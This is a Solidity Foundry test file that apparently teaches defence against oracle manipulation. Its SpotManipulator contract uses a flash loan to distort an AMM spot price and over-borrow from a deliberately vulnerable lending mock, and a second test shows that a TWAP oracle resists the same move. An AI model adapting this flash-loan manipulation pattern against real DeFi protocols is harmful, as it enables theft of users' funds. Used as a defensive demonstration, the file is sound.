// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import { Test } from "forge-std/Test.sol";
import { ERC20Mintable } from "../../src/02-erc4626-inflation-defense/ERC20Mintable.sol";
import { SimpleAmm } from "../../src/04-twap-oracle-manipulation-defense/SimpleAmm.sol";
import { FlashLender } from "../../src/04-twap-oracle-manipulation-defense/FlashLender.sol";
import { VulnerableSpotLending } from "../../src/04-twap-oracle-manipulation-defense/VulnerableSpotLending.sol";
import { TwapOracle } from "../../src/04-twap-oracle-manipulation-defense/TwapOracle.sol";
import { FixedTwapLending } from "../../src/04-twap-oracle-manipulation-defense/FixedTwapLending.sol";
import { IERC20 } from "forge-std/interfaces/IERC20.sol";
import { IFlashBorrower } from "../../src/04-twap-oracle-manipulation-defense/FlashLender.sol";

contract SpotManipulator is IFlashBorrower {
    SimpleAmm amm;
    VulnerableSpotLending lending;
    IERC20 token1;
    FlashLender lender;

    constructor(SimpleAmm amm_, VulnerableSpotLending lending_, FlashLender lender_) {
        amm = amm_;
        lending = lending_;
        lender = lender_;
        token1 = amm.token1();
    }

    function run(uint256 flashAmount) external {
        lender.flashLoan(flashAmount, "");
    }

    function onFlashLoan(address, uint256 amount, uint256 fee, bytes calldata) external override {
        token1.approve(address(amm), amount);
        amm.swap(false, amount);

        uint256 max = lending.maxBorrow(address(this));
        lending.borrow(max);

        uint256 repay = amount + fee;
        require(token1.balanceOf(address(this)) >= repay, "repay");
        token1.transfer(msg.sender, repay);
    }
}

contract TwapManipulationTest is Test {
    uint256 constant RESERVE0 = 1_000_000 ether;
    uint256 constant RESERVE1 = 1_000_000 ether;

    ERC20Mintable token0;
    ERC20Mintable token1;
    SimpleAmm amm;
    FlashLender flashLender;

    function setUp() public {
        token0 = new ERC20Mintable("Token0", "T0", 18);
        token1 = new ERC20Mintable("Token1", "T1", 18);
        token0.mint(address(this), 10_000_000 ether);
        token1.mint(address(this), 10_000_000 ether);
        amm = new SimpleAmm(token0, token1, RESERVE0, RESERVE1);
        token0.transfer(address(amm), RESERVE0);
        token1.transfer(address(amm), RESERVE1);
        flashLender = new FlashLender(token1);
        token1.mint(address(flashLender), 2_000_000 ether);
    }

    function test_vulnerableSpotLending_singleBlockSpotDistortion() public {
        VulnerableSpotLending lending = new VulnerableSpotLending(amm);
        token1.mint(address(lending), 5_000_000 ether);

        SpotManipulator attacker = new SpotManipulator(amm, lending, flashLender);
        uint256 collateral = 100_000 ether;
        token0.mint(address(attacker), collateral);

        vm.startPrank(address(attacker));
        token0.approve(address(lending), collateral);
        lending.depositCollateral(collateral);
        vm.stopPrank();

        uint256 fairMax = lending.maxBorrow(address(attacker));

        vm.prank(address(attacker));
        attacker.run(50_000 ether);

        uint256 debt = lending.debt(address(attacker));
        assertGt(lending.spotPrice(), (fairMax * 1e18) / collateral, "spot should increase versus fair baseline");
        assertGt(debt, fairMax + (fairMax / 10), "manipulated spot inflates borrow capacity in one block");
    }

    function test_fixedTwapLending_resistsSingleBlockManipulation() public {
        TwapOracle oracle = new TwapOracle(amm);
        FixedTwapLending lending = new FixedTwapLending(oracle);
        token1.mint(address(lending), 5_000_000 ether);

        address borrower = makeAddr("borrower");
        uint256 collateral = 50_000 ether;
        token0.mint(borrower, collateral);

        vm.warp(block.timestamp + oracle.MIN_WINDOW() + 1);
        oracle.update();
        vm.warp(block.timestamp + oracle.MIN_WINDOW() + 1);

        vm.startPrank(borrower);
        token0.approve(address(lending), collateral);
        lending.depositCollateral(collateral);
        vm.stopPrank();

        uint256 twapBefore = oracle.twapSinceLastUpdate();

        token1.mint(borrower, 900_000 ether);
        vm.startPrank(borrower);
        token1.approve(address(amm), 900_000 ether);
        amm.swap(false, 900_000 ether);
        vm.expectRevert(bytes("deviation"));
        lending.maxBorrow(borrower);
        vm.stopPrank();

        assertGt(amm.spotPrice1e18(), twapBefore + (twapBefore / 10));
    }
}
